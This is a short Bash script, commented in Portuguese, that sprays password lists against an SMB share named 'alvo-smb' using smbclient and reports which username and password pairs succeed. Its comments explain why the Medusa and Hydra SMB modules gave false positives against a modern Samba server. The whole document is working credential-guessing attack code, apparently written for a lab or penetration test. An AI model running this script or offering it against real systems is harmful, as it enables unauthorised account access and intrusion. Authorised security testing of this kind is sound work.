#!/bin/bash
# Password spraying no SMB (alvo-smb), usando smbclient em vez de medusa/hydra.
#
# Por que nao medusa/hydra: o modulo smbnt do Medusa nao fala SMB2/3 com o Samba moderno
# ("Unknown security mode request") e reporta toda tentativa como "FOUND" com um codigo de
# erro, falso positivo. O modulo smb2 do Hydra fez o teste de sanidade dele (uma senha
# aleatoria antes de comecar), recebeu sucesso nesse teste tambem e avisou
# "might accept any credential", reportando 28 de 30 senhas como validas. Testando na mao
# com smbclient, uma senha errada FALHA corretamente (NT_STATUS_LOGON_FAILURE), entao o
# problema e dos modulos SMB desses dois programas contra essa versao de Samba, nao do
# servidor. Por isso o spray aqui usa smbclient, testando se consegue listar o compartilhado.
#
# Uso: bash spray_smb.sh usuarios_smb.txt senhas.txt
set -u
ALVO="//alvo-smb/publico"
USUARIOS="$1"
SENHAS="$2"
TOTAL=0
ENCONTRADAS=0

while IFS= read -r USUARIO; do
  [ -z "$USUARIO" ] && continue
  while IFS= read -r SENHA; do
    [ -z "$SENHA" ] && continue
    TOTAL=$((TOTAL + 1))
    if smbclient "$ALVO" -U "$USUARIO%$SENHA" -c "ls" >/tmp/smb_saida.txt 2>&1; then
      echo "ENCONTRADO: usuario=$USUARIO senha=$SENHA"
      ENCONTRADAS=$((ENCONTRADAS + 1))
    else
      MOTIVO=$(grep -o "NT_STATUS_[A-Z_]*" /tmp/smb_saida.txt | head -1)
      echo "tentativa $TOTAL: usuario=$USUARIO senha=$SENHA -> falhou ($MOTIVO)"
    fi
  done < "$SENHAS"
done < "$USUARIOS"

echo "----"
echo "tentativas=$TOTAL credenciais_encontradas=$ENCONTRADAS"
